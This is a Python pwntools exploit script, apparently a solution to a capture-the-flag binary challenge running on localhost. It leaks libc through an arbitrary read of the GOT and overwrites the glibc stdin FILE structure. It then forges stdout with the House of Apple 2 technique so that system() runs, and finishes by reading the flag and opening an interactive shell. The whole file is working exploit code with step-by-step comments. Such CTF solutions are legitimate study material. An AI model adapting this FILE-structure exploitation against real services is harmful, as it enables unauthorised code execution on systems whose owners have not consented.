import time
from pathlib import Path

from pwncli import io_file

from pwn import ELF, context, p64, remote

sleep = time.sleep

DISTRIB = Path(__file__).resolve().parent.parent / "distrib"

elf = ELF(str(DISTRIB / "main"))
libc = ELF(str(DISTRIB / "libc.so.6"))

context.binary = elf
context.log_level = "info"

p = remote("127.0.0.1", 22020)


def sla(x):
    return p.sendlineafter(b"> ", x)


def sa(x):
    return p.sendafter(b"> ", x)


def arbread(addr):
    sla(b"1")
    sa(p64(addr))
    q = p.recvline().split(b": ")[1].split(b"[")[0].decode()[:-4]
    return int(bytes.fromhex(q)[::-1].hex(), 16)


def arbwrite(addr, data):
    sla(b"2")
    sa(p64(addr))
    sleep(0.1)
    sa(data)


# 1. Leak libc from puts@GOT (the binary is not PIE, so the GOT is at a fixed
#    address) and rebase.
leak = arbread(elf.got["puts"])
libc.address = leak - libc.sym["puts"]
print(hex(leak), hex(libc.address))

# 2. There is no exit() path any more, so the usual exit-handler / GOT tricks
#    are out. Point stdin's buffer at its own FILE struct, then feed input: the
#    next refill reads our bytes straight into _IO_2_1_stdin_, so we rewrite
#    stdin in place to keep input flowing while we corrupt it.
arbwrite(libc.sym["_IO_2_1_stdin_"] + 0x38, p64(libc.sym["_IO_2_1_stdin_"]))

fs = p64(0xFBAD208B)
fs += p64(libc.sym["_IO_2_1_stdin_"]) * 6
fs += p64(libc.sym["_IO_2_1_stdout_"])
fs += p64(libc.sym["_IO_2_1_stdout_"] + 0xE0)
p.send(fs)
sleep(0.1)

# 3. House of Apple 2 on stdout: forge its vtable to _IO_wfile_jumps so the very
#    next write to stdout (the menu's printf) runs system() with our command.
file = io_file.IO_FILE_plus_struct()
payload = file.house_of_apple2_execmd_when_do_IO_operation(
    libc.sym["_IO_2_1_stdout_"],
    libc.sym["_IO_wfile_jumps"],
    libc.sym["system"],
)
file._lock = libc.sym["_IO_2_1_stdout_"] + 0x500
p.send(file.__bytes__())
sleep(0.3)

p.sendline(b"cat flag.txt")
p.interactive()
